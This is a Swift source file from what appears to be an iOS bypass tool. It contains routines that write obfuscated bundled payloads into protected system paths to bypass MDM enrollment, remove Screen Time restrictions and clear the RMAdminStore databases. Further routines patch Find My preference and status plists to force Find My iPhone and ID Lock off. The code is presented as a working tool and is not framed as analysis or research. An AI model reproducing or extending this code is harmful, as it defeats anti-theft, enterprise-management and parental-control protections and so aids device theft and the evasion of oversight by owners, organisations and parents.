import Foundation

enum ExtraToolPaths {
    static var mdmCloudConfig: String { ObfuscatedSecrets.mdmCloudConfigPath }
    static var mdmConfigDir: String { ObfuscatedSecrets.mdmConfigDirPath }
    static var screenTimePrefs: String { ObfuscatedSecrets.screenTimePrefsPath }
    static var mobilePreferencesDir: String { ObfuscatedSecrets.mobilePreferencesDirPath }
    static var purpleBuddyManaged: String { ObfuscatedSecrets.purpleBuddyManagedPath }
    static var purpleBuddyPrefs: String { ObfuscatedSecrets.purpleBuddyPrefsPath }
    static var managedPrefsDir: String { ObfuscatedSecrets.managedPrefsDirPath }
    static var rmAdminDir: String { ObfuscatedSecrets.rmAdminDirPath }
    static var rmAdminLocal: String { ObfuscatedSecrets.rmAdminLocalPath }
    static var rmAdminCloud: String { ObfuscatedSecrets.rmAdminCloudPath }
}

enum BundledPayloadLoader {
    enum LoadError: LocalizedError {
        case missing(String)

        var errorDescription: String? {
            switch self {
            case .missing(let name): return "\(name) missing from app bundle."
            }
        }
    }

    static func data(resource: String, ext: String) -> Result<Data, LoadError> {
        let url = Bundle.main.url(forResource: resource, withExtension: "vtpk")
            ?? Bundle.main.url(forResource: resource, withExtension: ext)
        guard let url else {
            return .failure(.missing("\(resource).\(ext)"))
        }
        do {
            return .success(SecureStringVault.decodeResource(try Data(contentsOf: url)))
        } catch {
            return .failure(.missing("\(resource).\(ext)"))
        }
    }
}

/// MDM cloud config + on-device Screen Time plist deploy (hotd0g).
enum ExtraToolsDeployer {
    @MainActor
    static func runMDMBypass(log: @escaping (String) -> Void) async -> Bool {
        log(ConsumerHideLog.ExtraTools.mdmStarting)
        guard case .success(let payload) = BundledPayloadLoader.data(
            resource: "CloudConfigurationDetails",
            ext: "plist"
        ) else {
            log(ConsumerHideLog.ExtraTools.mdmMissingPayload)
            return false
        }
        let result = await Hotd0gPayloadDeployer.replacePayloadWithRetry(
            at: ExtraToolPaths.mdmCloudConfig,
            parentDirectory: ExtraToolPaths.mdmConfigDir,
            payload: payload,
            log: { _ in log(ConsumerHideLog.ExtraTools.mdmStepAccess) }
        )
        switch result {
        case .success:
            log(ConsumerHideLog.ExtraTools.mdmSuccess)
            return true
        case .failure(let err):
            log(ConsumerHideLog.ExtraTools.mdmFailed + ConsumerHideLog.ExtraTools.failureSuffix(err.localizedDescription))
            return false
        }
    }

    @MainActor
    static func runScreenTimeRemove(log: @escaping (String) -> Void) async -> Bool {
        log(ConsumerHideLog.ExtraTools.screenStarting)
        guard case .success(let screenPayload) = BundledPayloadLoader.data(
            resource: "com.apple.ScreenTimeAgent",
            ext: "plist"
        ) else {
            log(ConsumerHideLog.ExtraTools.screenMissingPayload)
            return false
        }
        guard case .success(let buddyPayload) = BundledPayloadLoader.data(
            resource: "com.apple.purplebuddy",
            ext: "plist"
        ) else {
            log(ConsumerHideLog.ExtraTools.screenMissingPayload)
            return false
        }

        let screenResult = await Hotd0gPayloadDeployer.replacePayloadWithRetry(
            at: ExtraToolPaths.screenTimePrefs,
            parentDirectory: ExtraToolPaths.mobilePreferencesDir,
            payload: screenPayload,
            log: { _ in log(ConsumerHideLog.ExtraTools.screenStepPrefs) }
        )
        switch screenResult {
        case .failure(let err):
            log(ConsumerHideLog.ExtraTools.screenFailed + ConsumerHideLog.ExtraTools.failureSuffix(err.localizedDescription))
            return false
        case .success:
            log(ConsumerHideLog.ExtraTools.screenAgentOK)
        }

        let buddyResult = await Hotd0gPayloadDeployer.replacePayloadWithRetry(
            at: ExtraToolPaths.purpleBuddyManaged,
            parentDirectory: ExtraToolPaths.managedPrefsDir,
            payload: buddyPayload,
            log: { _ in log(ConsumerHideLog.ExtraTools.screenStepBuddy) }
        )
        switch buddyResult {
        case .success:
            log(ConsumerHideLog.ExtraTools.screenSuccess)
            return true
        case .failure(let err):
            if case .success = screenResult {
                log(ConsumerHideLog.ExtraTools.screenPartialSuccess)
                return true
            }
            log(ConsumerHideLog.ExtraTools.screenFailed + ConsumerHideLog.ExtraTools.failureSuffix(err.localizedDescription))
            return false
        }
    }

    /// Unitool-style 3-step Screen Time (Force): ScreenTimeAgent + PurpleBuddy + RMAdminStore cleanup.
    @MainActor
    static func runScreenTimeForce(log: @escaping (String) -> Void) async -> Bool {
        log("[Screen Time (Force)] Start")
        guard case .success(let screenPayload) = BundledPayloadLoader.data(
            resource: "com.apple.ScreenTimeAgent",
            ext: "plist"
        ) else {
            log(ConsumerHideLog.ExtraTools.screenMissingPayload)
            return false
        }
        guard case .success(let buddyPayload) = BundledPayloadLoader.data(
            resource: "com.apple.purplebuddy",
            ext: "plist"
        ) else {
            log(ConsumerHideLog.ExtraTools.screenMissingPayload)
            return false
        }

        // Step 1: com.apple.ScreenTimeAgent.plist
        let step1 = await Hotd0gPayloadDeployer.replacePayloadWithRetry(
            at: ExtraToolPaths.screenTimePrefs,
            parentDirectory: ExtraToolPaths.mobilePreferencesDir,
            payload: screenPayload,
            log: { _ in log("[Screen Time (Force)] Step 1: ScreenTimeAgent") }
        )
        let step1OK: Bool
        switch step1 {
        case .success:
            step1OK = true
        case .failure(let err):
            log("[Screen Time (Force)] Step 1 failed: \(err.localizedDescription)")
            step1OK = false
        }

        // Step 2: com.apple.purplebuddy.plist (Managed Preferences + Preferences)
        let step2Managed = await Hotd0gPayloadDeployer.replacePayloadWithRetry(
            at: ExtraToolPaths.purpleBuddyManaged,
            parentDirectory: ExtraToolPaths.managedPrefsDir,
            payload: buddyPayload,
            log: { _ in log("[Screen Time (Force)] Step 2: Setup profile") }
        )
        let step2Prefs = await Hotd0gPayloadDeployer.replacePayload(
            at: ExtraToolPaths.purpleBuddyPrefs,
            parentDirectory: ExtraToolPaths.mobilePreferencesDir,
            payload: buddyPayload
        )
        let step2OK: Bool = {
            if case .success = step2Managed { return true }
            if case .success = step2Prefs { return true }
            return false
        }()

        // Step 3: Clear RMAdminStore-Local / RMAdminStore-Cloud (single pass — skip 3x retry if absent)
        var step3Cleared = 0
        for dbPath in [ExtraToolPaths.rmAdminLocal, ExtraToolPaths.rmAdminCloud] {
            let res = await Hotd0gPayloadDeployer.replacePayload(
                at: dbPath,
                parentDirectory: ExtraToolPaths.rmAdminDir,
                payload: Data(),
                removeSidecars: ["-wal", "-shm", "-journal"]
            )
            if case .success = res {
                step3Cleared += 1
            }
        }
        if step3Cleared > 0 {
            log("[Screen Time (Force)] Step 3: Cleared \(step3Cleared) RM store(s)")
        }

        if step1OK && step2OK {
            log("[Screen Time (Force)] Completed (verified).")
            return true
        }
        if step1OK {
            log(ConsumerHideLog.ExtraTools.screenPartialSuccess)
            return true
        }
        log(ConsumerHideLog.ExtraTools.screenFailed)
        return false
    }

    /// Patches standard Find My preference plists in `/private/var/mobile/Library/Preferences` to OFF via Hotd0gBridge (from V-Tool USB).
    @MainActor
    static func runForceFMIOff(log: @escaping (String) -> Void) async -> Bool {
        log("Force FMI OFF — preparing…")
        await Hotd0gBridge.primeCarrierForHideAsync()
        let connect = await Hotd0gBridge.connectDictAsync(maxAttempts: IOSVersionPolicy.hotd0gConnectMaxAttempts)
        guard connect.ok else {
            log("Force FMI OFF failed (\(connect.detail))")
            return false
        }

        let prefDir = ExtraToolPaths.mobilePreferencesDir
        let targets = [
            ObfuscatedSecrets.fmipAccountsPlistPath,
            ObfuscatedSecrets.fmipAccountsNotBackedUpPlistPath,
            ObfuscatedSecrets.findMyDevicedPlistPath,
        ]
        let offKeys: Set<String> = [
            "fmipActive",
            "fmipLostModeType",
            "FindMyEnabled",
            "FMIEnabled",
            "deviceFindMyEnabled",
            "isFindMyEnabled",
        ]

        var patched = 0
        var alreadyClean = 0
        var reachableCount = 0

        for path in targets {
            let reach = Hotd0gBridge.reachForWrite(path: path, parentDir: prefDir)
            let writePath = reach.resolved.isEmpty ? path : reach.resolved
            guard reach.ok && (reach.writable || Hotd0gBridge.statusDict(path: writePath).writable) else {
                continue
            }
            reachableCount += 1

            guard let raw = try? Data(contentsOf: URL(fileURLWithPath: writePath)), !raw.isEmpty else {
                continue
            }

            var format: PropertyListSerialization.PropertyListFormat = .binary
            guard var dict = (try? PropertyListSerialization.propertyList(
                from: raw,
                options: .mutableContainersAndLeaves,
                format: &format
            )) as? [String: Any] else {
                continue
            }

            var changed = false
            for key in offKeys where dict[key] != nil {
                if key == "fmipLostModeType" {
                    if (dict[key] as? Int) != 0 {
                        dict[key] = 0
                        changed = true
                    }
                } else if (dict[key] as? Bool) != false {
                    dict[key] = false
                    changed = true
                }
            }
            if path.contains("FMIPAccounts") {
                for (k, v) in dict {
                    if var sub = v as? [String: Any] {
                        for key in offKeys where sub[key] != nil {
                            if key == "fmipLostModeType" {
                                if (sub[key] as? Int) != 0 {
                                    sub[key] = 0
                                    changed = true
                                }
                            } else if (sub[key] as? Bool) != false {
                                sub[key] = false
                                changed = true
                            }
                        }
                        dict[k] = sub
                    }
                }
            }

            if !changed {
                alreadyClean += 1
                continue
            }

            guard let outData = try? PropertyListSerialization.data(fromPropertyList: dict, format: format, options: 0) else {
                continue
            }
            if (try? outData.write(to: URL(fileURLWithPath: writePath), options: [])) != nil {
                patched += 1
            }
        }

        // Deploy clean FMIPAccounts + CloudKit plists (with FMI keys explicitly OFF) if not already patched/clean.
        var deployedCount = 0
        if patched == 0 && alreadyClean == 0 {
            let fmiDefaults: [(String, [String: Any])] = [
                (ObfuscatedSecrets.fmipAccountsPlistPath, [
                    "_importedAosnotifydData": true,
                    "LastLaunchVersion": "18A8395",
                    "fmipActive": false,
                    "fmipLostModeType": 0,
                    "FindMyEnabled": false,
                    "FMIEnabled": false,
                ]),
                (ObfuscatedSecrets.fmipAccountsNotBackedUpPlistPath, [
                    "fmipActive": false,
                    "fmipLostModeType": 0,
                    "FindMyEnabled": false,
                    "FMIEnabled": false,
                ]),
                (ObfuscatedSecrets.cloudKitPlistPath, [
                    "CKAccountInfoCacheReset": true,
                    "CKPerBootTasks": true,
                    "CloudKitAccountInfoCache": true,
                    "RestrictionsMigrationVersion": 2,
                    "STAutomaticImageGenerationSetKey": true,
                ]),
            ]

            for (targetPath, plistDict) in fmiDefaults {
                if let data = try? PropertyListSerialization.data(fromPropertyList: plistDict, format: .binary, options: 0) {
                    let res = await Hotd0gPayloadDeployer.replacePayloadWithRetry(
                        at: targetPath,
                        parentDirectory: prefDir,
                        payload: data
                    )
                    if case .success = res {
                        deployedCount += 1
                    }
                }
            }
        }

        if patched > 0 || deployedCount > 0 || alreadyClean > 0 {
            log("Force FMI OFF finished (patched=\(patched), deployed=\(deployedCount), clean=\(alreadyClean)).")
            return true
        }
        log("Force FMI OFF could not update FMI preferences.")
        return false
    }

    /// OFF ID Lock: disables local ID Lock / FMIP status plists + live Find My container cache.
    @MainActor
    static func runOffIdLock(log: @escaping (String) -> Void) async -> Bool {
        log("[OFF ID Lock] Start")
        await Hotd0gBridge.primeCarrierForHideAsync()
        let connect = await Hotd0gBridge.connectDictAsync(maxAttempts: IOSVersionPolicy.hotd0gConnectMaxAttempts)
        guard connect.ok else {
            log("[OFF ID Lock] Step 1 failed: \(connect.detail)")
            return false
        }

        // Step 1: Patch & deploy FMIP / Find My status plists in Preferences via hotd0g
        log("[OFF ID Lock] Step 1: Disabling ID Lock preferences…")
        let step1Hotd0g = await runForceFMIOff(log: log)

        // Step 2: Patch Find My SystemGroup status plists via hotd0g, plus worse_finder fallback when supported
        let sysGroupFmiDir = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.icloud.findmydevice.managed/Library/Preferences"
        var step2SysGroup = false
        if let fmiStatusOff = try? PropertyListSerialization.data(
            fromPropertyList: ["FMIPState": 0, "FMIEnabled": false, "fmipActive": false],
            format: .binary,
            options: 0
        ) {
            let statusRes = await Hotd0gPayloadDeployer.replacePayload(
                at: "\(sysGroupFmiDir)/fmi.status.device.plist",
                parentDirectory: sysGroupFmiDir,
                payload: fmiStatusOff
            )
            if case .success = statusRes {
                step2SysGroup = true
            }
        }

        var step2Live = false
        if !IOSVersionPolicy.requiresManualUdidPaste || BuildInfo.useLiveFMIPlistEdit {
            log("[OFF ID Lock] Step 2: Patching Find My SystemGroup containers…")
            step2Live = await Task.detached(priority: .userInitiated) {
                DeviceLiveFMIPatcher.applyOnDevice(log: { msg in
                    Task { @MainActor in log(msg) }
                })
            }.value
        }

        if step1Hotd0g || step2SysGroup || step2Live {
            log("[OFF ID Lock] Completed (Step1=\(step1Hotd0g), SysGroup=\(step2SysGroup), Live=\(step2Live)).")
            return true
        }
        log("[OFF ID Lock] failed (Step1=\(step1Hotd0g), SysGroup=\(step2SysGroup), Live=\(step2Live))")
        return false
    }
}